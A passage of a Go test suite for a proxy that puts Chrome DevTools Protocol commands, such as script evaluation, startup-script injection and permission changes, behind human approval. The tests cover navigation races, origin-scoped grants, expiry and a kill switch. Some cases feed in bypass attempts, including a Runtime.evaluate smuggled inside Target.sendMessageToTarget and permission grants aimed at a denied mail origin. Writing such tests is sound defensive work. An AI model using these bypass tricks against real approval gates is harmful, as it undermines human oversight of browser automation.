		"origin":      "https://other.org",
	})
	pendingOther := waitForPendingCount(t, h.prx, 1, 2*time.Second)
	if pendingOther[0].Domain != "other.org" || pendingOther[0].Origin != "https://other.org:443" {
		t.Fatalf("expected approval bound to other.org (https://other.org:443), got %+v", pendingOther[0])
	}
	if err := h.prx.DecideApproval(pendingOther[0].ID, proxy.ApprovalDeny); err != nil {
		t.Fatalf("DecideApproval(deny): %v", err)
	}
	if r := wsReadResponse(t, conn, 2*time.Second); r.Error == nil || r.Error.Code != proxy.ErrCodePolicyBlocked {
		t.Fatalf("expected denied Browser.grantPermissions to return -32003, got %+v", r)
	}

	// 4. Legacy alias Page.addScriptToEvaluateOnLoad & alternate-case runtime.evaluate MUST still gate.
	// Use a fresh tab without a 15m grant so we verify classification triggers the approval queue.
	wsSend(t, conn, 21, "Target.attachToTarget", "", map[string]any{"targetId": "T-other", "flatten": true})
	var arOther struct {
		SessionID string `json:"sessionId"`
	}
	_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &arOther)

	wsSend(t, conn, 22, "Page.addScriptToEvaluateOnLoad", arOther.SessionID, map[string]any{"scriptSource": "window.x=1"})
	pLegacy := waitForPendingCount(t, h.prx, 1, 2*time.Second)
	if pLegacy[0].ActionSummary != "Inject startup script" {
		t.Fatalf("expected Page.addScriptToEvaluateOnLoad summary 'Inject startup script', got %+v", pLegacy[0])
	}
	_ = h.prx.DecideApproval(pLegacy[0].ID, proxy.ApprovalDeny)
	_ = wsReadResponse(t, conn, 2*time.Second)

	wsSend(t, conn, 23, "runtime.evaluate", arOther.SessionID, map[string]any{"expression": "1"})
	pCase := waitForPendingCount(t, h.prx, 1, 2*time.Second)
	if pCase[0].ActionSummary != "Run JavaScript on page" {
		t.Fatalf("expected alternate-case runtime.evaluate to prompt, got %+v", pCase[0])
	}
	_ = h.prx.DecideApproval(pCase[0].ID, proxy.ApprovalDeny)
	_ = wsReadResponse(t, conn, 2*time.Second)

	// 5. Target.sendMessageToTarget MUST be hard-blocked (-32003) before queue.
	wsSend(t, conn, 24, "Target.sendMessageToTarget", "", map[string]any{
		"sessionId": arOther.SessionID,
		"message":   `{"id":1,"method":"Runtime.evaluate","params":{"expression":"1"}}`,
	})
	smResp := wsReadResponse(t, conn, 2*time.Second)
	if smResp.Error == nil || smResp.Error.Code != proxy.ErrCodePolicyBlocked {
		t.Fatalf("expected Target.sendMessageToTarget hard-blocked (-32003), got %+v", smResp)
	}

	// Verify NO Browser.grantPermissions ever reached upstream Chrome.
	h.upstream.mu.Lock()
	for _, call := range h.upstream.recordedMethods {
		if strings.EqualFold(call.Method, "Browser.grantPermissions") || strings.EqualFold(call.Method, "Target.sendMessageToTarget") {
			h.upstream.mu.Unlock()
			t.Fatalf("blocked method %q leaked upstream: %+v", call.Method, call)
		}
	}
	h.upstream.mu.Unlock()
}

func TestP1TOCTOUOriginChangeRejectsPendingApproval(t *testing.T) {
	t.Run("targetInfoChanged navigation from a.test to b.test cancels pending approval", func(t *testing.T) {
		h := newApprovalHarness(t, policy.Config{}, 5*time.Second, 15*time.Minute, 32, []proxy.TargetInfo{
			{TargetID: "T-nav", Type: "page", Title: "A", URL: "https://a.test/page"},
		})
		conn := h.dialBrowser(t)

		wsSend(t, conn, 1, "Target.attachToTarget", "", map[string]any{"targetId": "T-nav", "flatten": true})
		var ar struct {
			SessionID string `json:"sessionId"`
		}
		_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &ar)

		wsSend(t, conn, 2, "Runtime.evaluate", ar.SessionID, map[string]any{"expression": "window.doWrite()"})
		pending := waitForPendingCount(t, h.prx, 1, 2*time.Second)
		if pending[0].Domain != "a.test" {
			t.Fatalf("expected pending domain a.test, got %+v", pending[0])
		}

		// Navigate the target from a.test -> b.test while approval is pending.
		h.upstream.mu.Lock()
		h.upstream.targets["T-nav"] = proxy.TargetInfo{TargetID: "T-nav", Type: "page", Title: "B", URL: "https://b.test/page"}
		h.upstream.mu.Unlock()
		h.upstream.sendEvent(t, "Target.targetInfoChanged", "", map[string]any{
			"targetInfo": proxy.TargetInfo{TargetID: "T-nav", Type: "page", Title: "B", URL: "https://b.test/page"},
		})

		// Client MUST receive -32003 and pending queue MUST become empty.
		resp := wsReadResponse(t, conn, 2*time.Second)
		if resp.Error == nil || resp.Error.Code != proxy.ErrCodePolicyBlocked {
			t.Fatalf("expected -32003 after TOCTOU origin change, got %+v", resp)
		}
		waitForPendingCount(t, h.prx, 0, 2*time.Second)

		// Trying to approve the cancelled ID afterwards MUST fail.
		if err := h.prx.DecideApproval(pending[0].ID, proxy.ApprovalAllowOnce); err == nil {
			t.Fatal("expected DecideApproval on origin-changed approval to fail")
		}

		// Runtime.evaluate MUST NEVER have been forwarded upstream to b.test.
		h.upstream.mu.Lock()
		for _, call := range h.upstream.recordedMethods {
			if call.Method == "Runtime.evaluate" {
				h.upstream.mu.Unlock()
				t.Fatalf("TOCTOU bug: Runtime.evaluate was forwarded upstream after navigation to b.test!")
			}
		}
		h.upstream.mu.Unlock()
	})

	t.Run("Page.frameNavigated root frame change cancels pending approval", func(t *testing.T) {
		h := newApprovalHarness(t, policy.Config{}, 5*time.Second, 15*time.Minute, 32, []proxy.TargetInfo{
			{TargetID: "T-nav2", Type: "page", Title: "A", URL: "https://a.test/start"},
		})
		conn := h.dialBrowser(t)

		wsSend(t, conn, 1, "Target.attachToTarget", "", map[string]any{"targetId": "T-nav2", "flatten": true})
		var ar struct {
			SessionID string `json:"sessionId"`
		}
		_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &ar)

		wsSend(t, conn, 2, "Runtime.evaluate", ar.SessionID, map[string]any{"expression": "1"})
		_ = waitForPendingCount(t, h.prx, 1, 2*time.Second)

		// Root frame (no parentId) navigates to b.test.
		h.upstream.sendEvent(t, "Page.frameNavigated", ar.SessionID, map[string]any{
			"frame": map[string]any{
				"id":  "F-root",
				"url": "https://b.test/other",
			},
		})

		resp := wsReadResponse(t, conn, 2*time.Second)
		if resp.Error == nil || resp.Error.Code != proxy.ErrCodePolicyBlocked {
			t.Fatalf("expected -32003 on root Page.frameNavigated origin change, got %+v", resp)
		}
	})
}

func TestP1GrantsClearedOnRevocationAndUpstreamReconnect(t *testing.T) {
	t.Run("session revocation on denied navigation purges site grant", func(t *testing.T) {
		h := newApprovalHarness(t, policy.Config{}, 5*time.Second, 15*time.Minute, 32, []proxy.TargetInfo{
			{TargetID: "T1", Type: "page", URL: "https://example.com/"},
		})
		conn := h.dialBrowser(t)

		wsSend(t, conn, 1, "Target.attachToTarget", "", map[string]any{"targetId": "T1", "flatten": true})
		var ar struct {
			SessionID string `json:"sessionId"`
		}
		_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &ar)

		wsSend(t, conn, 2, "Runtime.evaluate", ar.SessionID, map[string]any{"expression": "1"})
		p := waitForPendingCount(t, h.prx, 1, 2*time.Second)
		if err := h.prx.DecideApproval(p[0].ID, proxy.ApprovalAllowSite15m); err != nil {
			t.Fatalf("DecideApproval: %v", err)
		}
		_ = wsReadResponse(t, conn, 2*time.Second)

		if _, grants := h.prx.Approvals(); len(grants) != 1 {
			t.Fatalf("expected 1 active grant, got %+v", grants)
		}

		// Navigate T1 to a denied domain -> triggers revokeTargetSessions -> MUST purge example.com grant!
		h.upstream.sendEvent(t, "Target.targetInfoChanged", "", map[string]any{
			"targetInfo": proxy.TargetInfo{TargetID: "T1", Type: "page", URL: "https://mail.google.com/"},
		})
		deadline := time.Now().Add(2 * time.Second)
		for time.Now().Before(deadline) {
			if _, grants := h.prx.Approvals(); len(grants) == 0 {
				break
			}
			time.Sleep(15 * time.Millisecond)
		}
		if _, grants := h.prx.Approvals(); len(grants) != 0 {
			t.Fatalf("expected site grant purged on session revocation, still have %+v", grants)
		}
	})

	t.Run("upstream disconnect and reconnect purges all grants and denies pending", func(t *testing.T) {
		h := newApprovalHarness(t, policy.Config{}, 5*time.Second, 15*time.Minute, 32, []proxy.TargetInfo{
			{TargetID: "T1", Type: "page", URL: "https://example.com/"},
			{TargetID: "T2", Type: "page", URL: "https://other.org/"},
		})
		conn := h.dialBrowser(t)

		wsSend(t, conn, 1, "Target.attachToTarget", "", map[string]any{"targetId": "T1", "flatten": true})
		var a1 struct {
			SessionID string `json:"sessionId"`
		}
		_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &a1)

		wsSend(t, conn, 2, "Target.attachToTarget", "", map[string]any{"targetId": "T2", "flatten": true})
		var a2 struct {
			SessionID string `json:"sessionId"`
		}
		_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &a2)

		// Grant 15m on example.com and leave pending on other.org.
		wsSend(t, conn, 3, "Runtime.evaluate", a1.SessionID, map[string]any{"expression": "1"})
		p := waitForPendingCount(t, h.prx, 1, 2*time.Second)
		_ = h.prx.DecideApproval(p[0].ID, proxy.ApprovalAllowSite15m)
		_ = wsReadResponse(t, conn, 2*time.Second)

		wsSend(t, conn, 4, "Runtime.evaluate", a2.SessionID, map[string]any{"expression": "2"})
		_ = waitForPendingCount(t, h.prx, 1, 2*time.Second)

		// Drop upstream connection abruptly.
		h.upstream.mu.Lock()
		upConn := h.upstream.upstreamConn
		h.upstream.mu.Unlock()
		_ = upConn.CloseNow()

		// Wait until disconnect clears pending & grants.
		deadline := time.Now().Add(3 * time.Second)
		for time.Now().Before(deadline) {
			pending, grants := h.prx.Approvals()
			if len(pending) == 0 && len(grants) == 0 && !h.prx.Status().UpstreamConnected {
				break
			}
			time.Sleep(15 * time.Millisecond)
		}
		if pending, grants := h.prx.Approvals(); len(pending) != 0 || len(grants) != 0 {
			t.Fatalf("expected 0 pending and 0 grants after upstream loss, got pending=%d grants=%d", len(pending), len(grants))
		}

		// Reconnect upstream and confirm example.com MUST prompt again.
		if err := h.prx.Connect(context.Background()); err != nil {
			t.Fatalf("reconnect proxy: %v", err)
		}
		conn2 := h.dialBrowser(t)
		wsSend(t, conn2, 10, "Target.attachToTarget", "", map[string]any{"targetId": "T1", "flatten": true})
		var a3 struct {
			SessionID string `json:"sessionId"`
		}
		_ = json.Unmarshal(wsReadResponse(t, conn2, 2*time.Second).Result, &a3)

		wsSend(t, conn2, 11, "Runtime.evaluate", a3.SessionID, map[string]any{"expression": "3"})
		p2 := waitForPendingCount(t, h.prx, 1, 2*time.Second)
		if p2[0].Domain != "example.com" {
			t.Fatalf("expected example.com to require fresh approval after reconnect, got %+v", p2[0])
		}
		_ = h.prx.DecideApproval(p2[0].ID, proxy.ApprovalDeny)
		_ = wsReadResponse(t, conn2, 2*time.Second)
	})
}

func TestP1SiteGrantStrictlyKeyedByCanonicalOriginSchemeAndPort(t *testing.T) {
	h := newApprovalHarness(t, policy.Config{}, 5*time.Second, 15*time.Minute, 32, []proxy.TargetInfo{
		{TargetID: "T-http", Type: "page", URL: "http://example.test/index"},
		{TargetID: "T-https-8443", Type: "page", URL: "https://example.test:8443/admin"},
		{TargetID: "T-https-443", Type: "page", URL: "https://example.test/app"},
	})
	conn := h.dialBrowser(t)

	attach := func(id int, targetID string) string {
		wsSend(t, conn, id, "Target.attachToTarget", "", map[string]any{"targetId": targetID, "flatten": true})
		var ar struct {
			SessionID string `json:"sessionId"`
		}
		_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &ar)
		return ar.SessionID
	}

	sidHTTP := attach(1, "T-http")
	sidHTTPS8443 := attach(2, "T-https-8443")
	sidHTTPS443 := attach(3, "T-https-443")

	// Grant 15m strictly on http://example.test:80.
	wsSend(t, conn, 10, "Runtime.evaluate", sidHTTP, map[string]any{"expression": "1"})
	p := waitForPendingCount(t, h.prx, 1, 2*time.Second)
	if p[0].Origin != "http://example.test:80" || p[0].Domain != "http://example.test" {
		t.Fatalf("expected origin http://example.test:80 and display domain http://example.test, got %+v", p[0])
	}
	if err := h.prx.DecideApproval(p[0].ID, proxy.ApprovalAllowSite15m); err != nil {
		t.Fatalf("DecideApproval(allow_site_15m): %v", err)
	}
	if r := wsReadResponse(t, conn, 2*time.Second); r.Error != nil {
		t.Fatalf("http://example.test initial call failed: %+v", r.Error)
	}

	// Same origin http://example.test:80 passes without prompting.
	wsSend(t, conn, 11, "Runtime.evaluate", sidHTTP, map[string]any{"expression": "2"})
	if r := wsReadResponse(t, conn, 2*time.Second); r.Error != nil {
		t.Fatalf("same-origin http://example.test should auto-allow: %+v", r.Error)
	}

	// Different scheme + port https://example.test:8443 MUST NOT reuse http://example.test grant!
	wsSend(t, conn, 12, "Runtime.evaluate", sidHTTPS8443, map[string]any{"expression": "3"})
	p8443 := waitForPendingCount(t, h.prx, 1, 2*time.Second)
	if p8443[0].Origin != "https://example.test:8443" || p8443[0].Domain != "example.test:8443" {
		t.Fatalf("expected https://example.test:8443 prompt, got %+v", p8443[0])
	}
	_ = h.prx.DecideApproval(p8443[0].ID, proxy.ApprovalDeny)
	if r := wsReadResponse(t, conn, 2*time.Second); r.Error == nil || r.Error.Code != proxy.ErrCodePolicyBlocked {
		t.Fatalf("expected denied -32003 for https://example.test:8443, got %+v", r)
	}

	// Different scheme https://example.test:443 MUST NOT reuse http://example.test grant!
	wsSend(t, conn, 13, "Runtime.evaluate", sidHTTPS443, map[string]any{"expression": "4"})
	p443 := waitForPendingCount(t, h.prx, 1, 2*time.Second)
	if p443[0].Origin != "https://example.test:443" || p443[0].Domain != "example.test" {
		t.Fatalf("expected https://example.test:443 prompt, got %+v", p443[0])
	}
	_ = h.prx.DecideApproval(p443[0].ID, proxy.ApprovalDeny)
	_ = wsReadResponse(t, conn, 2*time.Second)
}

func TestP1LateDecisionPastExpiryDeadlineRejectedDeterministically(t *testing.T) {
	// Use a long wall timeout (5s) with deterministic virtual clock check OR 80ms expiry
	// where virtual clock advances to +150ms before the wall timer fires, proving Decide()
	// enforces the absolute ExpiresAt deadline under the mutex even when timer delivery is delayed!
	h := newApprovalHarness(t, policy.Config{}, 80*time.Millisecond, 15*time.Minute, 32, []proxy.TargetInfo{
		{TargetID: "T1", Type: "page", URL: "https://example.com/"},
	})
	conn := h.dialBrowser(t)

	wsSend(t, conn, 1, "Target.attachToTarget", "", map[string]any{"targetId": "T1", "flatten": true})
	var ar struct {
		SessionID string `json:"sessionId"`
	}
	_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &ar)

	wsSend(t, conn, 2, "Runtime.evaluate", ar.SessionID, map[string]any{"expression": "window.late()"})
	p := waitForPendingCount(t, h.prx, 1, 2*time.Second)

	// Advance deterministic clock to 150ms past creation (> 80ms expiry) BEFORE calling DecideApproval.
	h.advanceClock(150 * time.Millisecond)

	err := h.prx.DecideApproval(p[0].ID, proxy.ApprovalAllowOnce)
	if !errors.Is(err, proxy.ErrApprovalExpired) {
		t.Fatalf("expected ErrApprovalExpired on late decision at 150ms for 80ms expiry, got %v", err)
	}

	resp := wsReadResponse(t, conn, 2*time.Second)
	if resp.Error == nil || resp.Error.Code != proxy.ErrCodePolicyBlocked {
		t.Fatalf("expected -32003 denial on expired approval, got %+v", resp)
	}

	// Verify Runtime.evaluate was NEVER forwarded upstream.
	h.upstream.mu.Lock()
	for _, call := range h.upstream.recordedMethods {
		if call.Method == "Runtime.evaluate" {
			h.upstream.mu.Unlock()
			t.Fatal("expired approval illegally forwarded Runtime.evaluate upstream!")
		}
	}
	h.upstream.mu.Unlock()
}

func TestP2LockDeliversPolicyBlockedErrorBeforeClosingClientSocket(t *testing.T) {
	h := newApprovalHarness(t, policy.Config{}, 5*time.Second, 15*time.Minute, 32, []proxy.TargetInfo{
		{TargetID: "T1", Type: "page", URL: "https://example.com/"},
	})
	conn := h.dialBrowser(t)

	wsSend(t, conn, 1, "Target.attachToTarget", "", map[string]any{"targetId": "T1", "flatten": true})
	var ar struct {
		SessionID string `json:"sessionId"`
	}
	_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &ar)

	wsSend(t, conn, 42, "Runtime.evaluate", ar.SessionID, map[string]any{"expression": "1+1"})
	_ = waitForPendingCount(t, h.prx, 1, 2*time.Second)

	h.prx.Lock("kill_switch_test")

	// Client MUST deterministically receive the -32003 JSON-RPC error for request id 42 BEFORE WS close!
	resp := wsReadResponse(t, conn, 2*time.Second)
	if string(resp.ID) != "42" {
		t.Fatalf("expected JSON-RPC response for id 42, got id=%s resp=%+v", string(resp.ID), resp)
	}
	if resp.Error == nil || resp.Error.Code != proxy.ErrCodePolicyBlocked {
		t.Fatalf("expected -32003 reply before socket close on Lock(), got %+v", resp)
	}
}

func TestP0SetPermissionMultiOriginPolicyAndNoSingleSiteGrant(t *testing.T) {
	h := newApprovalHarness(t, policy.Config{}, 5*time.Second, 15*time.Minute, 32, []proxy.TargetInfo{
		{TargetID: "T-ex", Type: "page", Title: "Example", URL: "https://example.com/app"},
	})
	conn := h.dialBrowser(t)

	// Attach and issue a 15m site grant for https://example.com:443.
	wsSend(t, conn, 1, "Target.attachToTarget", "", map[string]any{"targetId": "T-ex", "flatten": true})
	var ar struct {
		SessionID string `json:"sessionId"`
	}
	_ = json.Unmarshal(wsReadResponse(t, conn, 2*time.Second).Result, &ar)
	sid := ar.SessionID

	wsSend(t, conn, 2, "Runtime.evaluate", sid, map[string]any{"expression": "1"})
	p := waitForPendingCount(t, h.prx, 1, 2*time.Second)
	if err := h.prx.DecideApproval(p[0].ID, proxy.ApprovalAllowSite15m); err != nil {
		t.Fatalf("DecideApproval(allow_site_15m): %v", err)
	}
	if r := wsReadResponse(t, conn, 2*time.Second); r.Error != nil {
		t.Fatalf("initial Runtime.evaluate failed: %+v", r.Error)
	}

	// 1. Browser.setPermission with allowed origin + denied embeddedOrigin MUST hard-block (-32003) BEFORE queue.
	for i, params := range []map[string]any{
		{
			"permission":     map[string]any{"name": "geolocation"},
			"setting":        "granted",
			"origin":         "https://example.com",
			"embeddedOrigin": "https://mail.google.com",
		},
		{
			"permission":      map[string]any{"name": "geolocation"},
			"setting":         "granted",
			"origin":          "https://example.com",
			"embeddingOrigin": "https://mail.google.com",
		},
		{
			"permission":     map[string]any{"name": "geolocation"},
			"setting":        "granted",
			"origin":         "https://mail.google.com",
			"embeddedOrigin": "https://example.com",
		},
		// Non-exact origin fields (url / domain / embeddedOrigin-only) MUST hard-block BEFORE queue.
		{
			"permission": map[string]any{"name": "geolocation"},
			"setting":    "granted",
			"url":        "https://example.com",
		},
		{
			"permission":     map[string]any{"name": "geolocation"},
			"setting":        "granted",
			"embeddedOrigin": "https://example.com",
		},
	} {
		wsSend(t, conn, 10+i, "Browser.setPermission", sid, params)
		resp := wsReadResponse(t, conn, 2*time.Second)
		if resp.Error == nil || resp.Error.Code != proxy.ErrCodePolicyBlocked {
			t.Fatalf("case %d: expected Browser.setPermission blocked (-32003), got %+v", i, resp)
		}
		if pending, _ := h.prx.Approvals(); len(pending) != 0 {
			t.Fatalf("case %d: blocked Browser.setPermission entered approval queue: %+v", i, pending)
		}
	}

	// 2. Two distinct allowed origins (origin + embeddedOrigin) MUST NOT reuse example.com's 15m grant,
	// MUST enqueue with CanGrantSite=false, and MUST reject allow_site_15m!
	for idx, secondKey := range []string{"embeddedOrigin", "embeddingOrigin"} {
		wsSend(t, conn, 30+idx, "Browser.setPermission", sid, map[string]any{
			"permission": map[string]any{"name": "notifications"},
			"setting":    "granted",
			"origin":     "https://example.com",
			secondKey:    "https://other.org",
		})
		pending := waitForPendingCount(t, h.prx, 1, 2*time.Second)
		if pending[0].CanGrantSite || pending[0].Origin != "" {
			t.Fatalf("%s: multi-origin setPermission MUST disable single-site grant, got %+v", secondKey, pending[0])
		}
		if err := h.prx.DecideApproval(pending[0].ID, proxy.ApprovalAllowSite15m); !errors.Is(err, proxy.ErrSiteGrantNotAllowed) {
			t.Fatalf("%s: expected ErrSiteGrantNotAllowed on allow_site_15m, got %v", secondKey, err)
		}
		// Only allow_once (or deny) may resolve multi-origin permission changes.
		if err := h.prx.DecideApproval(pending[0].ID, proxy.ApprovalAllowOnce); err != nil {
			t.Fatalf("%s: expected allow_once to succeed, got %v", secondKey, err)
		}
		if r := wsReadResponse(t, conn, 2*time.Second); r.Error != nil {
			t.Fatalf("%s: allow_once Browser.setPermission failed: %+v", secondKey, r.Error)
		}
	}

	// Confirm NO site grant was created for other.org.
	_, grants := h.prx.Approvals()
	for _, g := range grants {
		if strings.Contains(g.Origin, "other.org") || strings.Contains(g.Domain, "other.org") {
			t.Fatalf("multi-origin setPermission illegally created site grant: %+v", g)
		}
	}
}
